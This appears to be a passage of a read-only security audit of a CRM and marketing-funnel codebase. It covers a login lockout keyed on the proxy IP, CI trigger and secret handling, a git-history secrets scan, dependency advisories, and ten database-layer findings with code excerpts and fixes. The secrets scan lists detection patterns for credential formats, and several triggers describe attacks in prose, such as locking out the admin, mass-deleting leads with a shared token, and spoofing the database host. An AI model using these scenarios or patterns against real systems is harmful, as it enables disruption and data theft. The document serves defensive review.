**What.** The new `/api/spl-admin/login` on the public 1to1consult host keys its 10-failures/15-min guard on `req.ip`. 199-funnel-backend never sets `trust proxy`, and nginx connects from `127.0.0.1`, so every visitor shares one bucket.

```js
// 199-funnel-backend/src/routes/splAdmin.js:124-131
splAdminRouter.post('/login', ah(async (req, res) => {
  const ip = req.ip || 'unknown'
  if (!passwordHash()) return res.status(503).json({ error: 'admin password not configured' })
  if (tooManyFails(ip)) return res.status(429).json({ error: 'Too many attempts. Try again in 15 minutes.' })
  if (!checkPassword(req.body?.password)) {
    noteFail(ip)
```
```nginx
## deploy/nginx/1to1consult.myhealthschool.in.conf:29-34
    location ~ ^/(api|media|uploads)/ {
        proxy_pass http://127.0.0.1:8803;
        ...
        proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
```
(`grep -rn "trust proxy"` → only admin-backend and adfarmer.)

**Scenario.** Anyone sends 10 wrong passwords to `https://1to1consult.myhealthschool.in/api/spl-admin/login` every 15 minutes; the real admin gets 429 permanently and cannot update the "appointments remaining" box. (Side effect, not a vulnerability: brute force is also capped globally, which is good.) Each attempt also runs a blocking `scryptSync` (`splAdmin.js:33`).

**Fix.** `app.set('trust proxy', 1)` in 199-funnel-backend (after upgrading proxy-addr ≥2.0.8 per DEP-1, since that advisory becomes reachable once trust proxy is on), keep the per-IP bucket, and add a small global cap as well; use async `crypto.scrypt`.

---

### CI questions asked by the lead (answers)

1. **Can an outside/untrusted contribution trigger code on the self-hosted prod runner?** Not through the existing workflows: across every workflow version on all 9 refs, the only triggers are `push` (branch-filtered to `main` / `staging`, plus a `paths` filter for the site workflow) and `workflow_dispatch`; there is no `pull_request`, `pull_request_target`, `workflow_run` or `issue_comment` (`git log --all -p -- .github`). Remaining paths are unchanged from CI-1: (a) anyone with **write** access (or a leaked PAT/deploy key) pushes any branch carrying a new workflow with `runs-on: self-hosted` → it runs on the prod box with passwordless sudo; (b) a **fork PR** that adds its own `on: pull_request` + `runs-on: self-hosted` workflow — blocked only by repo settings (private repo with fork-PR workflows off, or approval required). Repo visibility and these settings were **not verifiable** (no `gh`, GitHub connector down).
2. **Are secrets passed safely?** Yes. Prod uses only `secrets.DISCORD_WEBHOOK_URL` (via `env:`, used as a quoted curl argument). Staging passes `STAGING_HOST/USER/SSH_KEY` to `appleboy/ssh-action@v1.2.0` (tag-pinned, CI-3). Untrusted event fields (`head_commit.message`, `actor`, `inputs.rebuild_all`) go through `env:` and are quoted; the Discord body is built with `jq --arg`. No `${{ }}` inside `run:` scripts except via env.
3. **Does anything print secrets?** No. No `set -x`; `curl -sf` prints no URL on failure; `npm ci`, `pm2 restart` and health checks print no env. The new migrate step prints only `host:port/db`, applied file names and Postgres error messages (`migrate.mjs:45,63,99`) — no credentials.
4. Minor: the prod job deploys `origin/main` at fetch time (`deploy.yml:84-85`), not `github.sha`; with the serial concurrency group this only means the Discord message can name an older SHA than what was deployed. No security impact.

### Secrets-in-history method and result

- `git log --all -p -U0` over 351 commits, added lines scanned for: `rzp_live_/rzp_test_`, `AKIA/ASIA`, `sk-…`, `AIza…`, `-----BEGIN … PRIVATE KEY-----`, service-account `"private_key"`, `postgres|mysql|mongodb|redis://user:pass@`, Meta `EAA…`, JWTs, GitHub tokens, Slack/Discord webhook URLs, `vsl_ro_/vsl_conv_/vsl_rpt_/mhs_ro_/nadi_` keys, `staff.<id>.<32hex>` tokens, `Bearer <20+>` literals, 64-hex strings, `?token=/key=/secret=` URLs, every `*PASSWORD|SECRET|TOKEN|API_KEY…= value` assignment, `password=`; plus a Shannon-entropy pass (≥32 chars, mixed case + digits, lockfiles/SVG excluded); plus commit messages; plus `--diff-filter=A` file names (.env/.pem/.key/credentials/service-account/.npmrc/.sql/.csv/.xlsx/.json).
- Hits, all classified:
  - `aibot-backend/.env.example` (ff4ec83): DB URL with password field, len 41, and `PGPASSWORD`, len 27 — lowercase placeholders, not real.
  - `aibot-backend/tests/test_schema_runtime_adaptation_live.py:302` (fde10a4): `sk-…` string, len 27 — a fake fixture value inserted into a test table to prove the bot does not leak it.
  - `admin-backend/scripts/mhs-import2.mjs:33`, `mhs-merge.mjs:28`: default user password, len 6 → **H-N26-2**.
  - ~130 other assignment hits are code (`process.env.X`, `os.getenv(`, `req.body?.password`, variable names such as `vsl_admin_token`).
  - Entropy hits: Voomly video ids (`spl-webinar-frontend/src/content.js`), Google Sheet ids (`organic.js:19`, `pennovate-sheet-sync.js:24` — identifiers, access governed by sharing), a base64 PNG in a `.gs` script, seed ids in `adfarmer/lib/model.js`. None are credentials.
  - Added data files: `migrations/0000_baseline.sql`, `*/db/schema.sql`, `deploy/staging/level-up-2026-11-26.sql` are schema-only (`pg_dump --no-owner --no-privileges`, 0 INSERTs, 0 phones/e-mails, 0 GRANT/OWNER). `aibot-backend/scripts/financial_dataset.sql` has 34 INSERTs with `@example.com` / `.example.com` addresses — synthetic demo data. Nothing else of concern.
- `.gitignore` still excludes `.env*` (except examples), `*.pem`, `*.key`, service-account/credentials JSON; tracked tree has only `aibot-backend/.env.example`.

### Dependencies — prod vs dev summary (npm audit, 26 Nov)

| Project | `--omit=dev` (shipped) | full (incl. dev) |
|---|---|---|
| admin-backend | 6: 3 high (express, body-parser, express-rate-limit), 3 mod (qs, exceljs, uuid) | same 6 (no devDependencies) |
| funnel-backend / funnel2-backend / 199-funnel-backend | 4 each: 2 critical (express, proxy-addr), 1 high (body-parser), 1 mod (qs) | same |
| admin-frontend | 5 high (axios, follow-redirects, image-size, pptxgenjs, pdfjs-dist) | 17 (16 high, 1 mod) |
| funnel / funnel2 / 199 / spl-webinar frontends | 0 | 13 each (12 high, 1 mod) |
| **all 4 backends (missed by npm audit)** | multer 1.4.5-lts.1: 10 high + 1 low (H-N26-1) | — |

aibot-backend: 87 lines in `requirements.txt`, every package pinned with `==` (e.g. fastapi 0.141.1, starlette 1.4.1, uvicorn 0.52.1, aiohttp 3.14.3, requests 2.34.2, urllib3 2.7.0, cryptography 50.0.0, Jinja2 3.1.6, pillow 12.3.0, pymupdf 1.28.2, pypdf 6.15.0, python-multipart 0.0.32, SQLAlchemy 2.0.51, psycopg2-binary 2.9.12, google-genai 2.17.0); `requirements-dev.txt` adds only pytest 8.3.4. **Not checked against vulnerability databases** — pip-audit unavailable. No change to aibot-backend since 3e7a26d.

### Areas checked with no issue

- Workflow triggers on all refs (no fork-reachable triggers); script-injection safety; secret handling and logging (see CI answers).
- `site-1to1consult.yml`: reads the nginx file from the exact pushed `$SHA`, `nginx -t`, restores the previous file on failure — unchanged and sound (apart from CI-1's blanket sudo).
- `deploy/staging/level-up-2026-11-26.sql`: schema-only, `IF NOT EXISTS` everywhere, no data, no grants, no secrets; meant to be run by hand on staging.
- `migrate.mjs`: parameterised inserts, file-name allow-list regex `^\d{4}_[a-z0-9_]+\.sql$`, per-file transaction with rollback, refuses to mark the baseline on a database missing baseline tables. Only the operational issues in H-N26-3.
- Migrations contain no GRANT / role changes / SECURITY DEFINER / COPY PROGRAM / credentials.
- 1to1consult TLS: TLS 1.2/1.3 only, HTTP→HTTPS 301, ACME webroot only; `client_max_body_size 2m`; no `autoindex`.
- `splAdmin.js` token design itself: scrypt hash in env, constant-time compares, 12 h expiry, key changes with the password (only the lockout keying is flagged, H-N26-4).
- Frontend env: only `VITE_API_URL`, `VITE_DIRECT_PAY`, `VITE_FREE_HOSTS`, `VITE_VSL_SRC`, `DEV` — no secrets in bundles.
- Note (dev-only, not production): `squeeze-pages/serve.js:71` listens on all interfaces and proxies `/api/*` to the local :8803 backend, which per its own comment uses the production DB and live Razorpay keys. Harmless on a trusted network; bind it to `127.0.0.1` to be safe on café/office Wi-Fi.

### Could not check

- GitHub repo settings (visibility, branch protection / rulesets on `main` and on `.github/workflows/**`, fork-PR workflow policy, runner group restrictions) — decides whether CI-1 is reachable by outsiders.
- Python dependency vulnerabilities (pip-audit not installed).
- Whether the H-N26-2 coach accounts exist in prod and still use the default password (no DB access by rule).
- Production nginx sites other than 1to1consult (not in the repo): doctorfarmer.org, admin host, consult, squeeze sites, guide.myhealthschool.in.

---

## B-I. I — Database connection and query layer (new)

## Area I — Database connection and query layer (re-audit 26 Nov 2026, main `652b437`)

Read-only review of the clone at `scratchpad/audit-main`. No database, staging or production
connection was made; nothing was changed. No credential values were met in these files
(the only secret-bearing inputs are `DATABASE_URL` / `MIGRATE_DATABASE_URL` / `SMS_DB_URL`,
read from the environment — no values in the repo).

### Files read

Read completely:
- `admin-backend/src/db.js` (75 lines); `funnel-backend/src/db.js`, `funnel2-backend/src/db.js`,
  `199-funnel-backend/src/db.js` (63 lines each — diffed against admin's: they differ only in
  having no `jit=off` option and a 3-attempt / 250 ms linear retry instead of 8 attempts).
- `*/src/lib/schema-guard.js` — 4 copies, **byte-identical** (MD5 `36ac700dafc27e6de16539bd3626441f` for all four), 73 lines.
- `admin-backend/migrations/0001`–`0012` (all lines).
- `admin-backend/migrations/0000_baseline.sql` — scanned, not line-read: 74 `CREATE TABLE`, 72 indexes,
  40 sequences, 136 `ALTER TABLE ONLY` (constraints/defaults), 1 `CREATE SCHEMA IF NOT EXISTS chat_memory`.
  **No** functions, triggers, views, `SECURITY DEFINER`, `GRANT`/`REVOKE`, `OWNER`, extensions, roles,
  policies or `SET search_path`. No credential values (only column names such as `token_hash`).
- `admin-backend/scripts/migrate.mjs`, `schema-baseline.mjs`, `schema-check.mjs`.
- `admin-backend/src/adfarmer/storage.js` (whole file, incl. the new guard line 150).
- `admin-backend/src/lib/setter-agent.js` (whole file).
- `computeFunnelComparison` in `admin-backend/src/routes/admin.js` 7940–8060 (commit `652b437`), plus
  the helpers it interpolates (`_ymd` 1314, `basisOf` 1636, `revenueSql` 1638).
- Workflow changes: `.github/workflows/deploy.yml` (whole job script) and `deploy-staging.yml` 1–70.
- Context read to answer the questions: `admin.js` auth middleware 196–356 and `/leads/delete` 2996–3014,
  `/me/profile` 423–445, `/caller/dial` 4800–4835; `199-funnel-backend/src/routes/admin.js` 28–80, 157–176;
  `199-funnel-backend/src/routes/leads.js` 60–125; `*/src/lib/funnel.js`; `routes/external.js` 55–135;
  `routes/mcp-tools.js` 555–730; `lib/meet-recordings.js` 185–215; `lib/storage.js` 95–115; `*/src/config.js` DB lines.

### Prior findings re-check

The 21 Nov audit had no Area I; the only DB items were two lines in the live/infra table.

| ID | Old severity | Status | Evidence |
|---|---|---|---|
| Infra: App ↔ DB traffic not encrypted (`ssl=off`, no `sslmode`) | Medium (shared infra) | **OPEN** (code unchanged; live state not re-checked — no DB access in this audit) | `admin-backend/src/config.js:41` `databaseSsl: process.env.DATABASE_SSL === 'true',` and `admin-backend/src/db.js:13` `ssl: config.databaseSsl ? { rejectUnauthorized: false } : false,` — default is still no TLS, and when switched on the certificate is not checked (see I-N26-4). Same in the three funnel `db.js`, `adfarmer/storage.js:128`, and `scripts/migrate.mjs:43` (`new pg.Client({ connectionString: url })`, TLS only if the URL carries `sslmode`). |
| Infra: `vsl_app` not superuser/createrole/createdb/bypassrls, 40-connection limit, no RLS | Info | **UNCHANGED / not re-checkable** | Nothing in code changes the role. New relevance: (a) every deploy now runs migrations **as the app role** (`migrate.mjs:32` `const url = process.env.MIGRATE_DATABASE_URL \|\| process.env.DATABASE_URL`), so the app role must keep full DDL/ownership rights — the schema guard is a code convention, not a privilege boundary (I-N26-6); (b) the default pool sizes of the four processes add up to more than the 40-connection limit (I-N26-3). |

### New findings

#### I-N26-1 — Medium — Deleting a lead now cascades through 11–12 history tables; any manager / team leader (and any ADMIN_TOKEN holder on the public funnel hosts) can wipe call history irreversibly

**What.** Migration 0004 (and 0008 for `lead_id`) made the lead's history tables `ON DELETE CASCADE`.
Before `7efea32`, `DELETE FROM leads` left calls, call notes, assignments, claims, coach moves,
Meet links/recordings etc. in place (orphaned, still readable and reconstructible). Now a single
bulk delete erases them in the same statement. The delete endpoint is not super-admin-only: every
elevated role passes (prior H3), and the three public funnel backends carry the same endpoint behind
the shared 13-character `ADMIN_TOKEN` (prior FUN-10) or a forged token (prior C1 if not yet rotated).
There is no soft delete, no archive table and backups were unconfirmed in the last audit.

**Code.**
`admin-backend/migrations/0004_lead_foreign_keys.sql:14-16,23`:
```sql
ALTER TABLE public.call_notes ADD CONSTRAINT call_notes_lead_phone_fkey FOREIGN KEY (lead_phone) REFERENCES public.leads (phone) ON UPDATE CASCADE ON DELETE CASCADE NOT VALID;
ALTER TABLE public.calls ADD CONSTRAINT calls_lead_phone_fkey FOREIGN KEY (lead_phone) REFERENCES public.leads (phone) ON UPDATE CASCADE ON DELETE CASCADE NOT VALID;
ALTER TABLE public.lead_assignments ADD CONSTRAINT lead_assignments_lead_phone_fkey FOREIGN KEY (lead_phone) REFERENCES public.leads (phone) ON UPDATE CASCADE ON DELETE CASCADE NOT VALID;
...
ALTER TABLE public.agent_hc_log ADD CONSTRAINT agent_hc_log_lead_phone_fkey FOREIGN KEY (lead_phone) REFERENCES public.leads (phone) ON UPDATE CASCADE ON DELETE CASCADE NOT VALID;
```
`admin-backend/src/routes/admin.js:2997-3012`:
```js
adminRouter.post(
  '/leads/delete',
  ah(async (req, res) => {
    const phones = Array.isArray(req.body?.phones)
      ? [...new Set(req.body.phones.map((p) => String(p).replace(/\D/g, '')).filter(Boolean))]
      : []
    ...
    const { rowCount } = await query(`DELETE FROM leads WHERE phone = ANY($1)`, [phones])
```
`admin-backend/src/routes/admin.js:242,251,256` (who reaches it):
```js
  if (ELEVATED_ROLES.includes(acc.role)) { req.role = 'admin'; req.isManager = true }
const MANAGER_ROLES = ['manager', 'assistant_manager', 'team_leader']
const ELEVATED_ROLES = [...MANAGER_ROLES, 'admin']
```
`199-funnel-backend/src/routes/admin.js:61` and `:173` (same in funnel-backend, funnel2-backend):
```js
  if (token === config.adminToken) { req.role = 'admin'; return next() }
...
    const { rowCount } = await query(`DELETE FROM leads WHERE phone = ANY($1)`, [phones])
```

**Trigger.** A team leader (or anyone with a forged manager token, or the funnel ADMIN_TOKEN) calls
`POST /api/admin/leads/delete` with `{"phones":[...every phone...]}` (phones are listable from
`GET /leads`). All leads go, and with them every `calls` row (recording URLs), `call_notes`,
`lead_assignments`, `hc_moves`, `hc_sends`, `lead_claim_requests`, `appt_change_requests`, `lead_repeats`,
`meet_links`, `agent_hc_log`, `agent_setter_log` (and, depending on trigger order, `meet_recordings` — I-N26-2).
Only `audit_logs` (no FK) records that a delete happened. A malicious or careless manager can also
delete a single lead to destroy the evidence trail of their own calls/claims.

**Fix.** (1) Make `/leads/delete` super-admin only (ADMIN_TOKEN path, not elevated staff) and remove
the endpoint from the three funnel backends. (2) Prefer a soft delete (`leads.deleted_at`) — or, if hard
delete must stay, copy the lead and its history into an archive table in the same transaction before
deleting. (3) Use `ON DELETE RESTRICT` (or `SET NULL` with the phone kept) on the audit-type tables
(`calls`, `call_notes`, `lead_assignments`, `hc_moves`, `lead_claim_requests`, `appt_change_requests`)
so history can never disappear as a side effect. (4) Confirm DB backups + a tested restore.

#### I-N26-2 — Low — `meet_recordings`: 0004 says "only loses the link (SET NULL)" but 0008 adds a CASCADE key; which one wins depends on trigger firing order (flips after a dump/restore)

**What.** `meet_recordings` now has two FKs to `leads` with opposite delete actions. Postgres fires the
two RI action triggers in trigger-name order (`RI_ConstraintTrigger_a_<oid>`). In production (0004 created
first → lower OID) the SET NULL fires first, its UPDATE fires `fill_lead_id` which sets `lead_id := NULL`,
and the CASCADE then finds nothing — the row survives as intended. In any database built from a
`pg_dump` (a restore after an incident, a staging refresh, a regenerated baseline) constraints are
recreated in name order, `meet_recordings_lead_id_fkey` < `meet_recordings_lead_phone_fkey`, so CASCADE fires
first and deleting a lead deletes its Meet-recording rows (the S3 objects remain but lose their index).

**Code.** `admin-backend/migrations/0004_lead_foreign_keys.sql:25`:
```sql
ALTER TABLE public.meet_recordings ADD CONSTRAINT meet_recordings_lead_phone_fkey FOREIGN KEY (lead_phone) REFERENCES public.leads (phone) ON UPDATE CASCADE ON DELETE SET NULL NOT VALID;
```
`admin-backend/migrations/0008_child_lead_id.sql:90-91`:
```sql
ALTER TABLE public.meet_recordings ADD CONSTRAINT meet_recordings_lead_id_fkey FOREIGN KEY (lead_id) REFERENCES public.leads (lead_id) ON DELETE CASCADE NOT VALID;
CREATE TRIGGER meet_recordings_fill_lead_id BEFORE INSERT OR UPDATE OF lead_phone ON public.meet_recordings FOR EACH ROW EXECUTE FUNCTION public.fill_lead_id('lead_phone');
```

**Trigger.** After a DR restore of production from a dump, an admin deletes a lead → its consult-recording
rows are deleted instead of unlinked; recordings can no longer be found from the CRM.

**Fix.** New migration: drop `meet_recordings_lead_id_fkey` and re-add it `ON DELETE SET NULL`, so both keys
agree regardless of order. Review the other "loose" tables the same way (they are already SET NULL on `lead_id`).

#### I-N26-3 — Low — Connection budget: default pools of the four processes total 44 against the 40-connection role limit; no pool-wide `statement_timeout`; the role-limit error is not retried

**What.** admin-backend opens two pools (main `max` 10 by default + Ad Farmer `max` 4) and each funnel
backend opens one with `max` 10 by default → 44 connections against `vsl_app`'s 40 (live fact from the last
audit), before counting the deploy-time migrate client, scripts, or a developer's backend on the 5432 tunnel
(the cause of the 24 Nov outage). There is no `statement_timeout` / `idle_in_transaction_session_timeout` on
the pools (only a few code paths set `SET LOCAL statement_timeout`), so slow requests hold connections. The
error Postgres returns when the *role* limit is hit — `too many connections for role "vsl_app"` — is not in
`RETRYABLE`, so it surfaces as an immediate 500.

**Code.** `admin-backend/src/db.js:20` `max: Number(process.env.PGPOOL_MAX) || 10,` (same in the three funnel
`db.js`); `admin-backend/src/adfarmer/storage.js:129` `max: 4,`; `admin-backend/src/db.js:45`:
```js
const RETRYABLE = /EHOSTUNREACH|ENETUNREACH|ECONNREFUSED|ECONNRESET|ETIMEDOUT|timeout exceeded when trying to connect|too many clients already|remaining connection slots are reserved/i
```

**Trigger.** Unauthenticated traffic to the three public funnel APIs (lead POSTs, payment-status polls) fills
their 30 connections; admin-backend then cannot open its 11th–14th connection and staff screens fail. Whether
this is reachable today depends on `PGPOOL_MAX` in the prod `.env` files, which this audit could not read.

**Fix.** Set `PGPOOL_MAX` per process so the sum (incl. Ad Farmer's 4 and 2–3 spare for deploys/ops) stays
below the role limit (e.g. admin 14 incl. AF, funnels 6 each); add `options: '-c statement_timeout=30s -c
idle_in_transaction_session_timeout=60s'` (with per-query overrides where a report needs longer); give
developers' tunnels a separate login role so they cannot consume the app's budget.

#### I-N26-4 — Low — When DB TLS is turned on, the server certificate is not verified

**What.** The only TLS switch is `DATABASE_SSL=true`, which sets `rejectUnauthorized: false`: encrypted, but
anyone able to intercept on the VPC path can present any certificate. Combined with the still-open infra item
(TLS off), the DB link is not authenticated at all. (`sslmode=verify-full` in the URL would also work — node-postgres
lets connection-string SSL settings override the `ssl` option — but nothing documents or enforces it.)

**Code.** `admin-backend/src/db.js:13`:
```js
  ssl: config.databaseSsl ? { rejectUnauthorized: false } : false,
```
`admin-backend/src/adfarmer/storage.js:128`:
```js
    ssl: process.env.DATABASE_SSL === "true" ? { rejectUnauthorized: false } : false,
```

**Trigger.** Another tenant/host on the shared VPC (the box runs ~10 other apps; the DB server ~20 databases)
ARP/DNS-spoofs 172.31.9.159 and terminates TLS with a self-signed cert → reads/changes every query, including
`users.pass_hash` reads and payment writes.

**Fix.** Enable SSL on the Postgres server; in code use `ssl: { rejectUnauthorized: true, ca: fs.readFileSync(process.env.DATABASE_CA) }`
(or `sslmode=verify-full&sslrootcert=...` in `DATABASE_URL`) in all five pools and `migrate.mjs`; fail to start
in production if TLS is off.

#### I-N26-5 — Low — Query retry treats `ECONNRESET` / `ETIMEDOUT` as "never reached the server", so a write can be re-run after it committed

**What.** The comments promise that only connection-establishment failures are retried "to keep payments/bookings
exactly-once", but the regex cannot tell establishment from mid-statement: a socket reset after an autocommit
`INSERT`/`UPDATE` was sent surfaces from node-postgres as `read ECONNRESET` (or `ETIMEDOUT` from keepalive),
which matches and is retried up to 7 more times (admin) / 2 more (funnels).

**Code.** `admin-backend/src/db.js:38-40,45,63-66`:
```js
// Connection-ESTABLISHMENT failures only — these mean the query never reached
// the server, so retrying is safe (no risk of double-applying a write). We do
// NOT retry mid-statement resets, to keep payments/bookings exactly-once.
...
      return await pool.query(text, params)
    } catch (e) {
      lastErr = e
      if (attempt === DB_MAX_ATTEMPTS || !RETRYABLE.test(e.message || '')) throw e
```

**Trigger.** A network blip after the DB committed `INSERT INTO lead_assignments ...` / `INSERT INTO call_notes ...`
/ a `hits = hits + 1` style update but before the reply → the helper re-sends it → duplicate history row or double
increment. Rows protected by `ON CONFLICT` are safe; plain inserts are not. Rare inside one VPC; more likely over the tunnel.

**Fix.** Retry only errors raised before the query was dispatched: check `e.code` in
(`ECONNREFUSED`, `EHOSTUNREACH`, `ENETUNREACH`, `53300`, `57P03`) and the pool's own "timeout exceeded when trying
to connect"; drop `ECONNRESET`/`ETIMEDOUT`, or retry them only for statements that start with `SELECT`.

#### I-N26-6 — Low — Migrate CI step: the production guard is always lifted, no statement timeout, no lock, no checksum; "expand-only" is not quite true

**What.** Reviewed for safety; it is mostly sound (each file in its own transaction, ROLLBACK on error, deploy stops
and rolls code back, 0003–0012 set `lock_timeout = '5s'`, prod deploys serialised by `concurrency:`). Remaining gaps:
- Both workflows pass `--production`, so the guard never protects CI; staging's step would migrate production if the
  staging box's `.env` ever pointed at it (the comment says the target "is this box's own .env DATABASE_URL").
- No `statement_timeout`: `lock_timeout` only bounds *waiting* for a lock. A migration like 0007 (adds a column, rewrites
  every `leads` row, builds a UNIQUE index and an FK in one transaction) holds ACCESS EXCLUSIVE on `leads` for its whole
  run, and every app query on `leads` queues behind it with no upper bound.
- No advisory lock: a manual `--apply --production` from a developer Mac during a CI deploy races it (second run fails
  on a non-`IF NOT EXISTS` CREATE and triggers a full deploy rollback).
- `schema_migrations` stores only the file name: an applied file edited later is silently never re-checked (only `schema-check.mjs` would notice).
- The deploy comment "Migrations only ADD (expand first), so a code rollback below still works" — 0004/0008 add FKs that
  reject history rows whose lead does not exist and change delete semantics (I-N26-1) for the *old* code as well.
- Migrations run with the app's own role, so the app role must hold DDL/ownership — the schema guard is a convention, not a privilege boundary (any `RUNTIME_DDL=on`, script or tunnel session can still change prod schema).

**Code.** `.github/workflows/deploy.yml:103-104` (and `deploy-staging.yml:63-64`):
```yaml
          STEP="migrate"
          (cd admin-backend && node scripts/migrate.mjs --deploy --production)
```
`admin-backend/scripts/migrate.mjs:36-37,88-94`:
```js
const isProd = (target.host === '127.0.0.1' && target.port === '5432') || target.host === '172.31.9.159' || target.db === 'vsl_funnel'
if ((APPLY || BASELINE || DEPLOY) && isProd && !PROD_OK) {
...
for (const f of pending) {
  const sql = fs.readFileSync(path.join(DIR, f), 'utf8')
  try {
    await c.query('BEGIN')
    await c.query(sql)
    await ensureLog()
    await c.query('INSERT INTO public.schema_migrations (name) VALUES ($1)', [f])
```

**Trigger.** A future migration that rewrites a hot table (or waits on a long report query that already holds a lock
it needs, then holds its own) freezes all lead reads/writes, including public registrations and payment webhooks, for
the length of the migration.

**Fix.** In `migrate.mjs`: `SELECT pg_advisory_lock(<const>)` at start; `SET LOCAL statement_timeout = '60s'` (override
per file with a header comment); store a SHA-256 of each file and refuse to continue if an applied file changed; in CI
replace `--production` with an explicit expected target (e.g. `--expect-db vsl_funnel` in deploy.yml, `--expect-db vsl_staging`
in staging) that the script compares with the URL. Longer term run migrations with a separate owner role and give the
app role only DML.

#### I-N26-7 — Low — `people` keeps name / e-mail / phone after the lead is deleted, and re-links a new lead to that old person

**What.** `leads_set_person` creates a `people` row for every new phone (from public registrations too). Deleting a lead
does not delete its person (no FK from people to leads, no trigger), so a "delete this person's data" request now leaves
their name, e-mail and phone behind in `people`. A later registration with that phone silently re-attaches to the old
person (`ON CONFLICT (phone) DO NOTHING`), keeping the first registrant's name/e-mail.

**Code.** `admin-backend/migrations/0007_lead_id_and_people.sql:44-53`:
```sql
CREATE FUNCTION public.leads_set_person() RETURNS trigger LANGUAGE plpgsql AS $$
BEGIN
    IF NEW.person_id IS NULL THEN
        INSERT INTO public.people (phone, name, email)
        VALUES (NEW.phone, nullif(trim(NEW.name), ''), nullif(trim(NEW.email), ''))
        ON CONFLICT (phone) DO NOTHING;
        SELECT person_id INTO NEW.person_id FROM public.people WHERE phone = NEW.phone;
```

**Trigger.** Admin deletes a lead on the customer's request; their PII remains in `people` (not visible in any screen,
API or MCP — `people` is excluded from both — but present in the DB and backups).

**Fix.** Add an AFTER DELETE trigger on `leads` that deletes the person when no other lead references it (or include
`people` in the delete endpoint), and document `people` in the data-retention list.

#### I-N26-8 — Low — Rule-break triggers funnel every offending write through one shared row (contention / deadlock), and the public `free` funnel hits it on every registration

**What.** `log_rule_break` and `users_sync_manager_ids` upsert one row per `(table, column, value)` inside the writer's
transaction. All writers that store the same out-of-list value serialise on that row until they commit, and two
multi-row transactions touching leads in different orders can deadlock (each holds a lead row, both want the counter
row). The public funnels' `parseFunnel` accepts `'free'`, which is not in `public.funnels`, so every free-funnel
registration (unauthenticated) takes that lock; a long import transaction writing the same value would make public
sign-ups wait for it.

**Code.** `admin-backend/migrations/0003_funnels_and_soft_rules.sql:45-48,53-54`:
```sql
    INSERT INTO public.data_rule_breaks AS b (table_name, column_name, value, example_key)
    VALUES (TG_TABLE_NAME, TG_ARGV[0], left(r ->> TG_ARGV[0], 200), r ->> TG_ARGV[1])
    ON CONFLICT (table_name, column_name, value)
    DO UPDATE SET hits = b.hits + 1, last_seen = now(), example_key = EXCLUDED.example_key;
...
CREATE TRIGGER leads_funnel_rule AFTER INSERT OR UPDATE OF funnel ON public.leads FOR EACH ROW
    WHEN (NEW.funnel IS NOT NULL AND NOT public.is_funnel(NEW.funnel)) EXECUTE FUNCTION public.log_rule_break('funnel', 'phone');
```
`199-funnel-backend/src/lib/funnel.js:2` `export const FUNNELS = ['paid', 'free']` (same in the other funnel backends).

**Trigger.** Concurrent bulk operations that set an unlisted value on overlapping leads → `deadlock detected`, one
operation aborts. Values are code-controlled (no attacker-chosen strings reach these columns from public routes —
`parseFunnel` normalises), so table growth is bounded.

**Fix.** Add `('free', 'Free masterclass')` to `public.funnels` (or log it as known); make the logger non-blocking —
insert into an append-only log table (no upsert) and aggregate later, or use `pg_try_advisory_xact_lock` and skip
the count when busy.

#### I-N26-9 — Low (latent) — `manager_id` is resolved from free-text names, and any staff member can rename themselves

**What.** Today no code reads `manager_id` / `assistant_manager_id`, so there is no impact yet. But the plan is that
the code will move to these ids (the "contract step"). They are derived by matching the team member's `manager` text
against **current display names**, including a bare first-name match, and `POST /me/profile` lets every setter/coach
set their own name freely. If team scoping or approvals are later based on `manager_id`, a setter who renames
themselves to a manager's name (or first name) can be resolved as that manager on the next save of a team member's row,
or make the match ambiguous (NULL) for everyone.

**Code.** `admin-backend/migrations/0006_users_manager_id.sql:12-18,34-35`:
```sql
CREATE FUNCTION public.user_id_by_name(n TEXT) RETURNS INTEGER LANGUAGE sql STABLE AS $$
    SELECT COALESCE(
        (SELECT CASE WHEN count(*) = 1 THEN min(id) END FROM public.users
          WHERE lower(trim(name)) = lower(trim(n))),
        (SELECT CASE WHEN count(*) = 1 THEN min(id) END FROM public.users
          WHERE lower(split_part(trim(name), ' ', 1)) = lower(trim(n)))
...
    NEW.manager_id := public.user_id_by_name(NEW.manager);
    NEW.assistant_manager_id := public.user_id_by_name(NEW.assistant_manager);
```
`admin-backend/src/routes/admin.js:425` `let name = String(req.body?.name || '').trim().slice(0, 120)`.

**Fix.** Before any code reads these ids: have the admin UI write `manager_id` directly (a picker of user ids), drop
the name-derived trigger, and restrict role holders / name changes of elevated users to admins.

#### I-N26-10 — Low (pre-existing, not introduced by 652b437) — `revenueSql()` casts coach free text to numeric; one odd amount breaks the whole Comparing report

**What.** The 652b437 rewrite of `computeFunnelComparison` is injection-safe (see below) and preserves the old semantics,
including this pre-existing weakness: `paid_amount` is free text (≤ 40 chars) from the coach form; `revenueSql` keeps only
digits and dots and casts to `numeric`, so a value like `1.2.3` makes the single aggregate query throw, and `Rs. 29000`
becomes `.29000` = ₹0.29. The new 0010/0011 views use the guarded `parse_amount()` and do not have this problem.

**Code.** `admin-backend/src/routes/admin.js:1638`:
```js
const revenueSql = (p = '') => `NULLIF(regexp_replace(COALESCE(${p}hc_data->>'paid_amount', ''), '[^0-9.]', '', 'g'), '')::numeric`
```
`admin-backend/src/routes/admin.js:12825` `paid_amount: s(b.paidAmount, 40),`

**Trigger.** A coach enters "29.000.00" on a full-payment conversion; once approved it is a `cmp_conv` row and
`GET /funnel-comparison` (and every report using `revenueSql`) returns 500 until someone edits the record.

**Fix.** Use `public.parse_amount(hc_data->>'paid_amount')` (already in the DB since 0010) inside `revenueSql`, and
validate `paidAmount` server-side with `moneyNum` on save.

### Areas checked with no issue

- **SQL injection in these paths: none found.** `db.js` only forwards `text, params`. The guard's look-ups are
  parameterised (`to_regclass($1)`, `attname = $2`). `setter-agent.js` builds only `$n` placeholders; `LIMIT` is a constant;
  `days` is bound into `make_interval(days => $1)`. `adfarmer/storage.js` binds every value (`$1::int`, `$2::date`).
  `computeFunnelComparison` (652b437): every interpolated fragment is code-defined — `BUILTIN` constants, `cmpTier`/`tierSql`,
  `notTest`, `funnelStageSql` with code-built `inRange`, `revenueSql()`; `from`/`to` pass `_ymd` (`/^\d{4}-\d{2}-\d{2}$/`) and
  are bound as `$1/$2`; `basis` is reduced to `'appt'|'activity'`. Migration `0005`'s dynamic SQL uses `format('%I')` over a
  literal list; `schema-check.mjs` interpolates only `vsl_schema_check_${Date.now()}`.
- **Schema guard bypass / fail-open: no security-relevant path.** The regex is anchored and only matches the
  "create-if-missing" forms; statement text is always code, so request input cannot make a real query be skipped.
